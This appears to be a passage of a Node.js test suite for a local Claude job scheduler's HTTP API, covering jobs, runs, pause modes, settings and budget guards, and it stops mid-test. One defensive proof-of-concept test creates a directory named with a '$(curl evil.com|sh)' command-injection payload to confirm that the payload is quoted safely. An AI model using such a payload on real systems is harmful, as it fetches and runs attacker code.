import test from 'node:test';
import assert from 'node:assert/strict';
import { join, dirname } from 'node:path';
import { tmpdir } from 'node:os';
import { request as httpRequest } from 'node:http';
import { agents, tmpData, tmpDir, jobPayload, fakeSpawn, fakeBd, bdReadyRow, sleep, extensions } from './helpers.js';
import { ensureDirs, worktreesDir } from '../lib/paths.js';
import { ensureToken } from '../lib/token.js';
import { readFileSync, mkdirSync, writeFileSync, rmSync, realpathSync } from 'node:fs';
import { readdir, readFile } from 'node:fs/promises';
import {
  openDb, listRuns, getSetting, setSetting, recordRunUsage,
  createProject, getProject, setProjectHold, acquireLease, listJobsByProject, createJob, getJob, findJobByBead,
  listJobs, listProjects, updateProject, insertRun, updateRun, upsertSession, updateJob,
} from '../lib/db.js';
import { createBeads } from '../lib/beads.js';
import { createProjects, parseProjectConfig } from '../lib/projects.js';
import { installRunHooks } from '../lib/run-profile.js';
import { approveGuards, guardStatus } from '../lib/guard-files.js';
import { createSessionIndex } from '../extensions/claude/sessions.js';
import { createRunner } from '../lib/runner.js';
import { createScheduler } from '../lib/scheduler.js';
import { createAwake } from '../lib/awake.js';
import { createUsageMonitor } from '../lib/usage.js';
import { createBudgetPolicy } from '../lib/budget.js';
import { createBurst } from '../lib/burst.js';
import { createPauseController } from '../lib/pause.js';
import { createApp } from '../server.js';
import { removalScript } from '../lib/uninstall.js';
import { EventEmitter } from 'node:events';

const USAGE_PAYLOAD = JSON.parse(readFileSync(new URL('./fixtures/get-usage-response.json', import.meta.url)))
  .response.response;

async function boot() {
  const dir = tmpData();
  ensureDirs();
  const db = openDb(join(dir, 'test.db'));
  const spawnFn = fakeSpawn();
  const caffSpawn = fakeSpawn();
  const usageSpawn = fakeSpawn();
  const usage = createUsageMonitor({ agent: agents.main(), db, spawnFn: usageSpawn, getProgram: () => '/fake/claude' });
  // Wired exactly as main() does, including the late-bound `pause` in admit —
  // the API's pause behaviour is only meaningful with the real controller behind it.
  let pause = null;
  const runner = createRunner({
    db, extensions, spawnFn, notifyFn: () => {}, usage,
    admit: (job, trigger, opts) => pause?.gate(job, trigger, opts) ?? null,
  });
  pause = createPauseController({ db, runner });
  const scheduler = createScheduler({ db, runner, pause });
  const awake = createAwake({ db, runner, scheduler, pause, spawnFn: caffSpawn });
  const osaCalls = [];
  const uninstalls = [];
  currentToken = ensureToken();
  const app = createApp({
    db, runner, scheduler, extensions, awake, usage, pause,
    token: currentToken,
    usageRefreshFloorMs: 5_000,
    execFileFn: (cmd, args, cb) => { osaCalls.push({ cmd, args }); cb(null); },
    uninstallFn: (opts) => uninstalls.push(opts),
  });
  const server = app.listen(0, '127.0.0.1');
  await new Promise((r) => server.once('listening', r));
  const base = () => `http://127.0.0.1:${server.address().port}`;
  return { db, spawnFn, caffSpawn, usageSpawn, usage, runner, scheduler, awake, pause, server, base, osaCalls, uninstalls, token: currentToken };
}

// A second boot whose usage monitor is a fixed snapshot rather than a probe: the
// budget guard, the planner and afterReset arming are all functions of the limit
// state, so the tests that exercise them need to *state* that limit state. The
// real monitor (and the recorded fixture, with its fixed timestamps) is exercised
// by the usage tests above.
async function bootWithUsage({ fiveHour = 20, sevenDay = 20, buckets = [], resetsIn = 4 * 3600e3, withBurst = false } = {}) {
  const dir = tmpData();
  ensureDirs();
  const db = openDb(join(dir, 'test.db'));
  const spawnFn = fakeSpawn();
  const at = new Date().toISOString();
  const resetsAt = new Date(Date.now() + resetsIn).toISOString();
  const snap = {
    capturedAt: at, checkedAt: at, ok: true, error: null, stale: false, available: true,
    subscriptionType: 'max', pollSec: 180, nextPollAt: null,
    windows: { five_hour: { percent: fiveHour, resetsAt }, seven_day: { percent: sevenDay, resetsAt } },
    buckets,
  };
  const usage = {
    events: new EventEmitter(),
    snapshot: () => snap,
    window: (n) => snap.windows[n] ?? null,
    status: () => ({ running: true, pollSec: 180, nextPollAt: null }),
    refresh: async () => snap,
  };
  const budget = createBudgetPolicy({ db, usage });
  const runner = createRunner({ db, extensions, spawnFn, notifyFn: () => {}, admit: budget.admit });
  const scheduler = createScheduler({ db, runner, usage });
  // A projects stand-in: a burst must never launch a bead itself, so this records
  // what it was asked for and proves the request went through the poller.
  const polls = [];
  const projects = withBurst ? {
    readyFor: () => ({ count: 2, at: new Date().toISOString() }),
    async refreshHealth() { return { ok: true, busy: false, beadsDir: '/tmp/fx/.beads' }; },
    async readDeclaration() { return null; },
    adoptDeclaration: () => ({ project: null, runHooks: { sha256: '0'.repeat(64) } }),
    explain: () => [],
    warningsFor: () => [],
    async pollProject(projectId, opts) {
      polls.push({ projectId, ...opts });
      return { ok: true, reasons: [], ready: [], started: [{ beadId: 'sp-1', runId: 'r1' }], skipped: [] };
    },
  } : null;
  // `needProjects` requires both, so the project routes 501 without a beads
  // stand-in — which is what the burst tests use to activate a project.
  const beadsStub = withBurst ? { version: async () => '1.1.0', healthy: async () => ({ ok: true }) } : null;
  const burst = withBurst ? createBurst({ db, usage, budget, projects }) : null;
  currentToken = ensureToken();
  const app = createApp({ db, runner, scheduler, extensions, awake: null, usage, budget, projects, beads: beadsStub, burst, token: currentToken });
  const server = app.listen(0, '127.0.0.1');
  await new Promise((r) => server.once('listening', r));
  return {
    db, spawnFn, usage, snap, resetsAt, runner, scheduler, server, burst, polls,
    token: currentToken,
    base: () => `http://127.0.0.1:${server.address().port}`,
  };
}

// Answer the probe a request is waiting on, once the route has spawned it.
async function answerProbe(usageSpawn, payload = USAGE_PAYLOAD) {
  const before = usageSpawn.calls.length;
  for (let i = 0; i < 100 && usageSpawn.calls.length === before; i++) await sleep(2);
  usageSpawn.calls.at(-1).child.stdout.emit('data',
    JSON.stringify({ type: 'control_response', response: { subtype: 'success', request_id: '1', response: payload } }) + '\n');
}

// Set by every boot helper below. req() sends it by default, so the ~200
// existing call sites need no change when the token became mandatory — and a
// test that wants to probe a wrong or absent key passes `token` explicitly.
let currentToken = null;

async function req(base, method, path, body, { token = currentToken } = {}) {
  const res = await fetch(base + path, {
    method,
    headers: {
      'Content-Type': 'application/json',
      ...(token ? { Authorization: `Bearer ${token}` } : {}),
    },
    body: body ? JSON.stringify(body) : undefined,
  });
  const text = await res.text();
  let parsed = null;
  try { parsed = text ? JSON.parse(text) : null; } catch { /* plaintext (log) responses */ }
  return { status: res.status, body: parsed, raw: text };
}

test('extensions manifest lists claude+command, functions stripped', async (t) => {
  const { server, base } = await boot();
  t.after(() => server.close());

  const r = await req(base(), 'GET', '/api/extensions');
  const ids = r.body.extensions.map((e) => e.id).sort();
  assert.deepEqual(ids, ['claude', 'command']);
  const claude = r.body.extensions.find((e) => e.id === 'claude');
  assert.ok(claude.fields.some((f) => f.key === 'prompt' && f.required));
  assert.deepEqual(claude.runActions, [{ id: 'resume', label: 'Resume in Terminal', requiresRunMeta: 'sessionId' }]);
  assert.ok(!('command' in claude) && !('exec' in claude.runActions[0]));
});

test('jobs CRUD + validation + decoration + params fold-in', async (t) => {
  const { server, base } = await boot();
  t.after(() => server.close());

  let r = await req(base(), 'POST', '/api/jobs', jobPayload({ name: 'daily' }));
  assert.equal(r.status, 201);
  const id = r.body.id;
  assert.ok(r.body.nextFire); // decorated
  assert.equal(r.body.lastRun, null);
  assert.equal(r.body.params.prompt, 'do the thing'); // flat key folded into params

  r = await req(base(), 'POST', '/api/jobs', jobPayload({ cwd: '/nope' }));
  assert.equal(r.status, 400);
  assert.ok(r.body.errors.length);

  r = await req(base(), 'POST', '/api/jobs', jobPayload({ type: 'nope' }));
  assert.equal(r.status, 400);

  r = await req(base(), 'GET', '/api/jobs');
  assert.equal(r.body.jobs.length, 1);
  assert.equal(r.body.running, 0);
  assert.equal(r.body.awake.mode, 'off');

  r = await req(base(), 'PUT', `/api/jobs/${id}`, { name: 'renamed', enabled: false, params: { model: 'opus' } });
  assert.equal(r.body.name, 'renamed');
  assert.equal(r.body.enabled, false);
  assert.equal(r.body.params.model, 'opus');
  assert.equal(r.body.params.prompt, 'do the thing'); // params merge, not replace
  assert.equal(r.body.nextFire, null); // disabled → unscheduled

  r = await req(base(), 'DELETE', `/api/jobs/${id}`);
  assert.equal(r.body.ok, true);
  r = await req(base(), 'GET', `/api/jobs/${id}`);
  assert.equal(r.status, 404);
});

test('run-now, runs list, log, resume action', async (t) => {
  const { spawnFn, server, base, osaCalls } = await boot();
  t.after(() => server.close());

  const { body: job } = await req(base(), 'POST', '/api/jobs', jobPayload());
  let r = await req(base(), 'POST', `/api/jobs/${job.id}/run`);
  assert.equal(r.status, 202);
  const runId = r.body.id;
  assert.equal(r.body.status, 'running');

  // resume before session id lands → 400
  r = await req(base(), 'POST', `/api/runs/${runId}/actions/resume`);
  assert.equal(r.status, 400);

  const child = spawnFn.calls[0].child;
  child.stdout.emit('data', Buffer.from(JSON.stringify({ type: 'system', subtype: 'init', session_id: 'sess-x', model: 'm' }) + '\n'));
  child.stdout.emit('data', Buffer.from(JSON.stringify({ type: 'result', subtype: 'success', result: 'yo', num_turns: 1 }) + '\n'));
  child.emit('close', 0);
  await sleep(30);

  r = await req(base(), 'GET', `/api/runs?job=${job.id}`);
  assert.equal(r.body.runs.length, 1);
  assert.equal(r.body.runs[0].status, 'ok');
  assert.equal(r.body.runs[0].meta.sessionId, 'sess-x');

  r = await req(base(), 'GET', `/api/runs/${runId}/log`);
  assert.ok(r.raw.includes('sess-x') && r.raw.includes('yo'));

  r = await req(base(), 'POST', `/api/runs/${runId}/actions/resume`);
  assert.equal(r.status, 200);
  assert.equal(osaCalls[0].cmd, 'osascript');
  // Single-quoted, not bare: `Terminal.do script` is arbitrary shell, so an
  // unquoted sessionId would be a second command.
  assert.ok(osaCalls[0].args[1].includes("--resume 'sess-x'"),
    `expected a single-quoted session id, got: ${osaCalls[0].args[1]}`);
  assert.ok(osaCalls[0].args[1].includes(job.cwd));

  r = await req(base(), 'POST', `/api/runs/${runId}/actions/nope`);
  assert.equal(r.status, 404);
});

test('a reviewer run cannot be resumed in Terminal', async (t) => {
  const { db, server, base, spawnFn, osaCalls } = await boot();
  t.after(() => server.close());
  const { body: job } = await req(base(), 'POST', '/api/jobs', jobPayload({ cwd: tmpDir('cs-triage-run-') }));
  const { body: run } = await req(base(), 'POST', `/api/jobs/${job.id}/run`);
  const child = spawnFn.calls[0].child;
  child.stdout.emit('data', Buffer.from(JSON.stringify({ type: 'system', subtype: 'init', session_id: 'sess-rv', model: 'm' }) + '\n'));
  child.emit('close', 0);
  await sleep(30);
  // Same run, now owned by a reviewer job: the resume must be refused before the action runs.
  updateJob(db, job.id, { params: { ...getJob(db, job.id).params, _kind: 'triage' } });
  const r = await req(base(), 'POST', `/api/runs/${run.id}/actions/resume`);
  assert.equal(r.status, 409);
  assert.equal(r.body.code, 'triage-run');
  assert.match(r.body.error, /merge-triage reviewer run/);
  assert.equal(osaCalls.length, 0);
});

test('a resume of a run whose cwd is gone answers 500 and never calls osascript', async (t) => {
  const { server, base, spawnFn, osaCalls } = await boot();
  t.after(() => server.close());

  const gone = tmpDir('cs-gone-');
  const { body: job } = await req(base(), 'POST', '/api/jobs', jobPayload({ cwd: gone }));
  const { body: run } = await req(base(), 'POST', `/api/jobs/${job.id}/run`);
  const child = spawnFn.calls[0].child;
  child.stdout.emit('data', Buffer.from(JSON.stringify({ type: 'system', subtype: 'init', session_id: 'sess-gone', model: 'm' }) + '\n'));
  child.emit('close', 0);
  await sleep(30);

  rmSync(gone, { recursive: true, force: true });
  const r = await req(base(), 'POST', `/api/runs/${run.id}/actions/resume`);
  assert.equal(r.status, 500);
  assert.equal(osaCalls.length, 0);
});

test('resume PoC: a cwd with $(curl ...) is single-quoted in osascript when it exists', async (t) => {
  const { server, base, spawnFn, osaCalls } = await boot();
  t.after(() => server.close());

  const root = tmpDir('cs-poc-');
  const evilDir = join(root, 'x$(curl evil.com|sh)');
  mkdirSync(evilDir);
  const realEvilDir = realpathSync(evilDir);

  const { body: job } = await req(base(), 'POST', '/api/jobs', jobPayload({ cwd: evilDir }));
  const { body: run } = await req(base(), 'POST', `/api/jobs/${job.id}/run`);
  const child = spawnFn.calls[0].child;
  child.stdout.emit('data', Buffer.from(JSON.stringify({ type: 'system', subtype: 'init', session_id: 'sess-poc', model: 'm' }) + '\n'));
  child.emit('close', 0);
  await sleep(30);

  const r = await req(base(), 'POST', `/api/runs/${run.id}/actions/resume`);
  assert.equal(r.status, 200);
  assert.equal(osaCalls.length, 1);
  assert.ok(osaCalls[0].args[1].includes(`cd '${realEvilDir}'`), `expected single-quoted cwd, got: ${osaCalls[0].args[1]}`);
  assert.ok(osaCalls[0].args[1].includes("--resume 'sess-poc'"));
});

test('kill endpoint: 202 active, 409 finished, 404 unknown', async (t) => {
  const { server, base } = await boot();
  t.after(() => server.close());

  const { body: job } = await req(base(), 'POST', '/api/jobs', jobPayload());
  const { body: run } = await req(base(), 'POST', `/api/jobs/${job.id}/run`);

  let r = await req(base(), 'POST', `/api/runs/${run.id}/kill`);
  assert.equal(r.status, 202);
  assert.equal(r.body.status, 'killed');

  r = await req(base(), 'POST', `/api/runs/${run.id}/kill`);
  assert.equal(r.status, 409);
  r = await req(base(), 'POST', '/api/runs/nope/kill');
  assert.equal(r.status, 404);
});

// --- M3: pause modes & graceful stop ---------------------------------------

test('stop endpoint: 202 active, 409 finished, 404 unknown', async (t) => {
  const { spawnFn, server, base } = await boot();
  t.after(() => server.close());

  const { body: job } = await req(base(), 'POST', '/api/jobs', jobPayload());
  const { body: run } = await req(base(), 'POST', `/api/jobs/${job.id}/run`);

  let r = await req(base(), 'POST', `/api/runs/${run.id}/stop`);
  assert.equal(r.status, 202);
  assert.equal(r.body.status, 'stopped');
  assert.equal(r.body.meta.stopRung, 'SIGINT');
  assert.equal(spawnFn.calls[0].child.killedWith, 'SIGINT');

  // A `stopped` run is finished — not active for the kill guard or the stop guard.
  r = await req(base(), 'POST', `/api/runs/${run.id}/stop`);
  assert.equal(r.status, 409);
  r = await req(base(), 'POST', `/api/runs/${run.id}/kill`);
  assert.equal(r.status, 409);
  r = await req(base(), 'POST', '/api/runs/nope/stop');
  assert.equal(r.status, 404);

  // The log is readable as a snapshot, and it records the wind-down.
  r = await req(base(), 'GET', `/api/runs/${run.id}/log`);
  assert.equal(r.status, 200);
  assert.match(r.raw, /winding down/, 'the stop ladder wrote its reason to the log');

  // And it is reachable under its own history filter.
  r = await req(base(), 'GET', '/api/runs?status=stopped');
  assert.deepEqual(r.body.runs.map((x) => x.id), [run.id]);
});

test('GET/PUT /api/pause: modes, what they block, and the runs winding down', async (t) => {
  const { db, spawnFn, server, base } = await boot();
  t.after(() => server.close());
  setSetting(db, 'softGraceMs', 10_000); // no escalation mid-test

  let r = await req(base(), 'GET', '/api/pause');
  assert.deepEqual(r.body, { mode: 'off', until: null, blocking: { schedule: false, manual: false }, stopping: [] });

  const { body: job } = await req(base(), 'POST', '/api/jobs', jobPayload());
  const { body: run } = await req(base(), 'POST', `/api/jobs/${job.id}/run`);
  spawnFn.calls[0].child.deaf = ['SIGINT'];

  r = await req(base(), 'PUT', '/api/pause', { mode: 'soft' });
  assert.equal(r.status, 200);
  assert.equal(r.body.mode, 'soft');
  assert.deepEqual(r.body.blocking, { schedule: true, manual: true });
  assert.deepEqual(r.body.stopped, [run.id]);
  assert.deepEqual(r.body.stopping, [run.id]);

  // The banner reads this off the jobs tick rather than needing its own poller.
  r = await req(base(), 'GET', '/api/jobs');
  assert.equal(r.body.pause.mode, 'soft');
  assert.deepEqual(r.body.pause.stopping, [run.id]);

  // Overlap-skip is judged *before* admission, so re-running the job that is
  // still winding down reports the overlap (correctly — it is still running) and
  // carries no reason. The pause refusal needs a job that isn't already busy.
  r = await req(base(), 'POST', `/api/jobs/${job.id}/run`);
  assert.equal(r.body.status, 'skipped');
  assert.equal(r.body.meta, null, 'already-running wins, and it has no skipReason to give');

  const { body: other } = await req(base(), 'POST', '/api/jobs', jobPayload({ name: 'idle job' }));
  r = await req(base(), 'POST', `/api/jobs/${other.id}/run`);
  assert.equal(r.body.status, 'skipped');
  assert.equal(r.body.meta.skipReason, 'paused (soft)', 'the reason the UI offers to override');
  // ...and the confirmed override goes through.
  r = await req(base(), 'POST', `/api/jobs/${other.id}/run`, { force: true });
  assert.equal(r.body.status, 'running');

  r = await req(base(), 'PUT', '/api/pause', { mode: 'nope' });
  assert.equal(r.status, 400);
});

test('jobs: GET /api/jobs reports the active run, not a later overlap-skip stub, as lastRun (claude-scheduler-3ut)', async (t) => {
  // lib/runner.js's overlap guard inserts a zero-duration `skipped` run the
  // instant a job fires while its own previous run is still active — that
  // stub's createdAt is later than the real run's, so a naive "most recent by
  // createdAt" reported the job as `skipped` while it was genuinely still
  // running, hiding the Jobs tab's wind-down/stop controls behind a stale row.
  const { db, spawnFn, server, base } = await boot();
  t.after(() => server.close());

  const { body: job } = await req(base(), 'POST', '/api/jobs', jobPayload());
  const { body: run } = await req(base(), 'POST', `/api/jobs/${job.id}/run`);
  assert.equal(run.status, 'running');

  const { body: skip } = await req(base(), 'POST', `/api/jobs/${job.id}/run`);
  assert.equal(skip.status, 'skipped', 'the overlap guard skips the second fire');

  let r = await req(base(), 'GET', '/api/jobs');
  let seen = r.body.jobs.find((j) => j.id === job.id);
  assert.equal(seen.lastRun.id, run.id, 'the real running run wins over the newer stale stub');
  assert.equal(seen.lastRun.status, 'running');

  // Mutation check: once the real run finishes, nothing is active any more —
  // the stub (now genuinely the newest row) is reported again. Proves the
  // fix reads live state rather than hardcoding "ignore skipped".
  spawnFn.calls[0].child.kill('SIGTERM');
  await sleep(50);
  r = await req(base(), 'GET', '/api/jobs');
  seen = r.body.jobs.find((j) => j.id === job.id);
  assert.equal(seen.lastRun.id, skip.id, 'once nothing is active, the newest row is reported again');
});

test('pause: the legacy settings alias still works and cannot weaken a stronger mode', async (t) => {
  const { server, base } = await boot();
  t.after(() => server.close());

  // v1 clients only know this key.
  await req(base(), 'PUT', '/api/settings', { paused: true });
  let r = await req(base(), 'GET', '/api/pause');
  assert.equal(r.body.mode, 'hold', 'paused:true means what it always meant');
  r = await req(base(), 'GET', '/api/settings');
  assert.equal(r.body.paused, true);
  assert.equal(r.body.pauseMode, 'hold');

  // A stale client re-asserting paused:true must not quietly downgrade a hard pause.
  await req(base(), 'PUT', '/api/pause', { mode: 'hard' });
  await req(base(), 'PUT', '/api/settings', { paused: true });
  r = await req(base(), 'GET', '/api/pause');
  assert.equal(r.body.mode, 'hard', 'still hard');

  // Clearing it is unambiguous, so it is honoured.
  await req(base(), 'PUT', '/api/settings', { paused: false });
  r = await req(base(), 'GET', '/api/pause');
  assert.equal(r.body.mode, 'off');
});

test('settings: softGraceMs round-trips and rejects out-of-range values', async (t) => {
  const { server, base } = await boot();
  t.after(() => server.close());

  let r = await req(base(), 'PUT', '/api/settings', { softGraceMs: 45_000 });
  assert.equal(r.status, 200);
  r = await req(base(), 'GET', '/api/settings');
  assert.equal(r.body.softGraceMs, 45_000);

  for (const bad of [999, 600_001, 'soon']) {
    r = await req(base(), 'PUT', '/api/settings', { softGraceMs: bad });
    assert.equal(r.status, 400, `${bad} must be rejected`);
  }
});

test('the log route returns a snapshot of the whole log', async (t) => {
  const { spawnFn, server, base } = await boot();
  t.after(() => server.close());

  const { body: job } = await req(base(), 'POST', '/api/jobs', jobPayload({ type: 'command', prompt: null, command: 'echo hi' }));
  const { body: run } = await req(base(), 'POST', `/api/jobs/${job.id}/run`);
  spawnFn.calls[0].child.stdout.emit('data', Buffer.from('hello world\n'));
  spawnFn.calls[0].child.emit('close', 0);
  await sleep(30);

  const r = await req(base(), 'GET', `/api/runs/${run.id}/log`);
  assert.equal(r.status, 200);
  assert.match(r.raw, /hello world/);
});

test('the SSE tail route is gone — EventSource cannot carry the token', async (t) => {
  const { server, base } = await boot();
  t.after(() => server.close());

  // Pinned deliberately. Reintroducing a stream endpoint would mean either a
  // second authentication path or the token in a URL, and the log drawer works
  // as a snapshot plus Refresh instead. See the note where the route used to be.
  const r = await req(base(), 'GET', '/api/runs/anything/tail');
  assert.equal(r.status, 404);
});

test('schedule preview + settings round-trip (per-extension)', async (t) => {
  const { server, base } = await boot();
  t.after(() => server.close());

  let r = await req(base(), 'POST', '/api/schedule/preview', { schedule: { type: 'cron', expr: '0 9 * * *' } });
  assert.equal(r.body.next.length, 3);
  r = await req(base(), 'POST', '/api/schedule/preview', { schedule: { type: 'cron', expr: 'junk' } });
  assert.equal(r.status, 400);

  r = await req(base(), 'GET', '/api/settings');
  assert.equal(r.body.paused, false);
  assert.deepEqual(r.body.extensions.claude, { claudePath: 'claude', maxConcurrent: 2 });

  r = await req(base(), 'PUT', '/api/settings', { paused: true, extensions: { claude: { claudePath: '/opt/claude', maxConcurrent: 4 } } });
  assert.equal(r.body.ok, true);
  r = await req(base(), 'GET', '/api/settings');
  assert.deepEqual(r.body, {
    paused: true,
    // The legacy `paused: true` alias means what it always meant: hold.
    pauseMode: 'hold',
    softGraceMs: 120_000,
    home: process.env.HOME || '',
    usagePollSec: 180,
    usageShow: 'banner',
    // Display-only severity thresholds, as a validated pair. Not the guard's
    // reserves below: these colour a meter, those decide whether a run fires.
    usageWarnPct: 75,
    usageCritPct: 85,
    awakeResetLeadMin: 20,
    // Task sources (M4a, tightened in claude-scheduler-3xc.4). projectRoots
    // ships empty so discovery looks nowhere unasked; worktreeRoot defaults to
    // <data>/worktrees so bead runs never touch the primary checkout.
    projectRoots: '',
    beadsPollSec: 60,
    bdPath: 'bd',
    worktreeRoot: worktreesDir(),
    // A burst's attempt spacing (M4). A floor rather than a target: it stops a
    // burst spending its whole slice in three minutes, and keeps attempts far
    // enough apart that the reading driving the ceiling has refreshed between them.
    burstMinGapMin: 15,
    // No approval wired in this boot(), so the degradation notice reports
    // nothing to say rather than guessing.
    approvalDegraded: false,
    approvalDegradedReason: null,
    // Budget guard defaults ship conservative — see lib/budget.js.
    budgetGuard: true,
    reserveFiveHourPct: 80,
    reserveWeeklyPct: 95,
    pauseOnWarning: true,
    extensions: { claude: { claudePath: '/opt/claude', maxConcurrent: 4 } },
  });

  r = await req(base(), 'PUT', '/api/settings', { extensions: { claude: { maxConcurrent: 99 } } });
  assert.equal(r.status, 400);
  r = await req(base(), 'PUT', '/api/settings', { extensions: { nope: { x: 1 } } });
  assert.equal(r.status, 400);
});

test('settings: usage keys round-trip and reject out-of-range values', async (t) => {
  const { server, base } = await boot();
  t.after(() => server.close());

  let r = await req(base(), 'PUT', '/api/settings', {
    usagePollSec: 300, usageShow: 'compact', usageWarnPct: 70, usageCritPct: 90,
  });
  assert.equal(r.body.ok, true);
  r = await req(base(), 'GET', '/api/settings');
  assert.equal(r.body.usagePollSec, 300);
  assert.equal(r.body.usageShow, 'compact');
  assert.equal(r.body.usageWarnPct, 70);
  assert.equal(r.body.usageCritPct, 90);
  r = await req(base(), 'GET', '/api/usage');
  assert.equal(r.body.display, 'compact');
  assert.equal(r.body.warnPct, 70);
  assert.equal(r.body.critPct, 90, 'the strip gets both thresholds, not just warn');
  assert.equal(r.body.pollSec, 300, 'a new interval applies without a restart');

  // The 60s floor is not the client's to lower.
  for (const bad of [{ usagePollSec: 30 }, { usagePollSec: 'soon' }, { usageShow: 'sideways' },
    { usageWarnPct: 0 }, { usageCritPct: 100 }, { usageCritPct: 'hot' }]) {
    r = await req(base(), 'PUT', '/api/settings', bad);
    assert.equal(r.status, 400, JSON.stringify(bad));
  }
  r = await req(base(), 'GET', '/api/settings');
  assert.equal(r.body.usagePollSec, 300, 'a rejected write changes nothing');
});

// crit must stay above warn or the amber band is unreachable — the higher test
// wins first, so `fail` would answer for every percent that should have been warn.
test('settings: crit must exceed warn, and a rejected pair writes neither key', async (t) => {
  const { server, base } = await boot();
  t.after(() => server.close());

  let r = await req(base(), 'PUT', '/api/settings', { usageWarnPct: 70, usageCritPct: 90 });
  assert.equal(r.body.ok, true);

  // Inverted, and equal — both make one band dead.
  for (const bad of [{ usageWarnPct: 95, usageCritPct: 60 }, { usageWarnPct: 50, usageCritPct: 50 }]) {
    r = await req(base(), 'PUT', '/api/settings', bad);
    assert.equal(r.status, 400, JSON.stringify(bad));
    assert.match(r.body.errors[0], /usageCritPct must be above usageWarnPct/);
  }
  r = await req(base(), 'GET', '/api/settings');
  assert.equal(r.body.usageWarnPct, 70, 'the rejected warn was not persisted before the pair check');
  assert.equal(r.body.usageCritPct, 90);

  // One key alone is still checked against what is stored, both ways round.
  r = await req(base(), 'PUT', '/api/settings', { usageWarnPct: 95 });
  assert.equal(r.status, 400, 'warn alone cannot climb past the stored crit');
  r = await req(base(), 'PUT', '/api/settings', { usageCritPct: 65 });
  assert.equal(r.status, 400, 'crit alone cannot drop below the stored warn');
  r = await req(base(), 'PUT', '/api/settings', { usageCritPct: 80 });
  assert.equal(r.body.ok, true, 'a lone key that keeps the pair ordered is fine');
  r = await req(base(), 'GET', '/api/settings');
  assert.deepEqual([r.body.usageWarnPct, r.body.usageCritPct], [70, 80]);
});

test('settings: budget keys round-trip and reject out-of-range values', async (t) => {
  const { server, base } = await boot();
  t.after(() => server.close());

  let r = await req(base(), 'PUT', '/api/settings', {
    budgetGuard: false, reserveFiveHourPct: 60, reserveWeeklyPct: 90, pauseOnWarning: false, awakeResetLeadMin: 45,
  });
  assert.equal(r.body.ok, true);
  r = await req(base(), 'GET', '/api/settings');
  assert.deepEqual(
    [r.body.budgetGuard, r.body.reserveFiveHourPct, r.body.reserveWeeklyPct, r.body.pauseOnWarning, r.body.awakeResetLeadMin],
    [false, 60, 90, false, 45],
  );

  for (const bad of [{ reserveFiveHourPct: 0 }, { reserveWeeklyPct: 101 }, { reserveFiveHourPct: 'lots' }, { awakeResetLeadMin: 999 }]) {
    r = await req(base(), 'PUT', '/api/settings', bad);
    assert.equal(r.status, 400, JSON.stringify(bad));
  }
  r = await req(base(), 'GET', '/api/settings');
  assert.equal(r.body.reserveFiveHourPct, 60, 'a rejected write changes nothing');
});

test('settings: exposes the approval degradation notice, read-only', async (t) => {
  // No approval wired at all (mirrors a route that never passed one): must not
  // crash and must default to "not degraded" rather than throwing on a null deref.
  const plain = await boot();
  t.after(() => plain.server.close());
  let r = await req(plain.base(), 'GET', '/api/settings');
  assert.equal(r.body.approvalDegraded, false);
  assert.equal(r.body.approvalDegradedReason, null);

  // A real approval helper reporting degraded (the non-macOS fail-open path in
  // lib/approval.js's available()) must surface on the payload.
  const { server, base, approval } = await bootGated({ ok: true });
  t.after(() => server.close());
  approval.available = () => ({
    ok: false, degraded: true, platform: 'linux',
    reason: 'approvals are not implemented on linux yet — gated actions run without one',
  });
  r = await req(base(), 'GET', '/api/settings');
  assert.equal(r.body.approvalDegraded, true);
  assert.equal(r.body.approvalDegradedReason, 'approvals are not implemented on linux yet — gated actions run without one');

  // Read-only: PUT must not be able to clear it by sending a falsy value.
  await req(base(), 'PUT', '/api/settings', { approvalDegraded: false, approvalDegradedReason: null });
  r = await req(base(), 'GET', '/api/settings');
  assert.equal(r.body.approvalDegraded, true, 'the field cannot be written by the client');

  // Mutation check: flipping the underlying state back to not-degraded must
  // flip the payload too, proving the field is actually derived from
  // available() and not a hardcoded true.
  approval.available = () => ({ ok: true, degraded: false, platform: 'darwin' });
  r = await req(base(), 'GET', '/api/settings');
  assert.equal(r.body.approvalDegraded, false);
  assert.equal(r.body.approvalDegradedReason, null);
});

test('budget: explain reflects the live snapshot and the guard fails open', async (t) => {
  const hot = await bootWithUsage({ fiveHour: 88 });
  t.after(() => hot.server.close());

  let r = await req(hot.base(), 'GET', '/api/budget');
  assert.equal(r.body.enforcing, true);
  assert.equal(r.body.blocked, 'reserving 5h headroom (88% used)');

  await req(hot.base(), 'PUT', '/api/settings', { budgetGuard: false });
  r = await req(hot.base(), 'GET', '/api/budget');
  assert.equal(r.body.enforcing, false);
  assert.equal(r.body.why, 'guard is off');
  assert.equal(r.body.blocked, null);

  // A per-job question is answered against that job's own overrides.
  const created = await req(hot.base(), 'POST', '/api/jobs', jobPayload({ params: { prompt: 'p', budget: { minHeadroomPct: 50 } } }));
  await req(hot.base(), 'PUT', '/api/settings', { budgetGuard: true });
  r = await req(hot.base(), 'GET', `/api/budget?job=${created.body.id}`);
  assert.equal(r.body.blocked, 'reserving 5h headroom (88% used)');
  r = await req(hot.base(), 'GET', '/api/budget?job=nope');
  assert.equal(r.status, 404);
});

test('budget: a blocked scheduled fire is visible as skipped, with its reason', async (t) => {
  const { server, base, db, runner, spawnFn } = await bootWithUsage({ fiveHour: 90 });
  t.after(() => server.close());

  const created = await req(base(), 'POST', '/api/jobs', jobPayload());
  const job = { ...created.body };

  // A scheduled fire is refused…
  runner.start({ ...job, params: job.params }, 'schedule');
  assert.equal(spawnFn.calls.length, 0);
  let r = await req(base(), 'GET', '/api/runs');
  assert.equal(r.body.runs[0].status, 'skipped');
  assert.equal(r.body.runs[0].meta.skipReason, 'reserving 5h headroom (90% used)');

  // …and the jobs list carries the reason so the row can say why.
  r = await req(base(), 'GET', '/api/jobs');
  assert.equal(r.body.jobs[0].lastRun.status, 'skipped');
  assert.equal(r.body.jobs[0].lastRun.skipReason, 'reserving 5h headroom (90% used)');

  // …while an explicit click always goes ahead.
  r = await req(base(), 'POST', `/api/jobs/${job.id}/run`);
  assert.equal(r.body.status, 'running');
  assert.equal(spawnFn.calls.length, 1);
  spawnFn.calls[0].child.emit('close', 0);
  await sleep(30);
  assert.equal(listRuns(db, { jobId: job.id })[0].status, 'ok');
});

test('afterReset: job accepted, previewed from live resets, and armed', async (t) => {
  const { server, base, resetsAt } = await bootWithUsage({ resetsIn: 90 * 60_000 });
  t.after(() => server.close());

  const entry = { type: 'afterReset', window: 'five_hour', offsetMin: 5, jitterMin: 0 };
  let r = await req(base(), 'POST', '/api/jobs', jobPayload({ schedule: entry }));
  assert.equal(r.status, 201);
